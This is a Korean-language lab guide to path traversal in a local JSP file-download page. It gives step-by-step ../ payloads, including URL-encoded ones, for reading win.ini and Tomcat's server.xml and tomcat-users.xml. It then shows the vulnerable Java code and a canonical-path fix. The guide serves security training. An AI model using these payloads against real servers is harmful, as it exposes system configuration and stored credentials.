# Path Traversal 실습 가이드

> **주의:** 격리된 실습 환경에서만 수행하십시오.

---

## 실습. 임의 파일 다운로드 (download.jsp)

### 목표
`file` 파라미터를 조작해 업로드 디렉토리 외부의 파일 다운로드

### 취약점 위치
`Webcontent/download.jsp`의 `file` 파라미터

### 공격 절차

**1단계. 정상 다운로드 확인**
게시글에 첨부파일을 업로드한 후 정상 다운로드 링크를 확인합니다:
```
http://localhost:8080/test/Webcontent/download.jsp?file=example.txt
```

**2단계. 경로 탈출 시도**
브라우저 주소창 또는 Burp Suite에서 `file` 파라미터를 변조합니다:

```
http://localhost:8080/test/Webcontent/download.jsp?file=../../../Windows/win.ini
```

또는 URL 인코딩:
```
http://localhost:8080/test/Webcontent/download.jsp?file=..%2F..%2F..%2FWindows%2Fwin.ini
```

**3단계. Tomcat 설정 파일 접근 시도**
```
file=../../conf/server.xml
file=../../conf/tomcat-users.xml
```

### 원리
취약한 코드:
```java
String fileName = request.getParameter("file");  // 검증 없음
String uploadPath = application.getRealPath("/Webcontent/upload");
String fullPath = uploadPath + File.separator + fileName;
// fullPath = "C:\...\upload\..\..\..\Windows\win.ini"
File file = new File(fullPath);
```
`../` 시퀀스로 디렉토리를 탈출해 서버의 임의 파일에 접근 가능

---

## 방어 방법 (학습 참고)

경로 정규화 후 업로드 디렉토리 내인지 확인:

```java
String fileName = request.getParameter("file");
File uploadDir  = new File(application.getRealPath("/Webcontent/upload"));
File targetFile = new File(uploadDir, fileName).getCanonicalFile();

// 정규화된 경로가 업로드 디렉토리 내에 있는지 확인
if (!targetFile.getPath().startsWith(uploadDir.getCanonicalPath())) {
    response.sendError(403, "접근 불가");
    return;
}
```
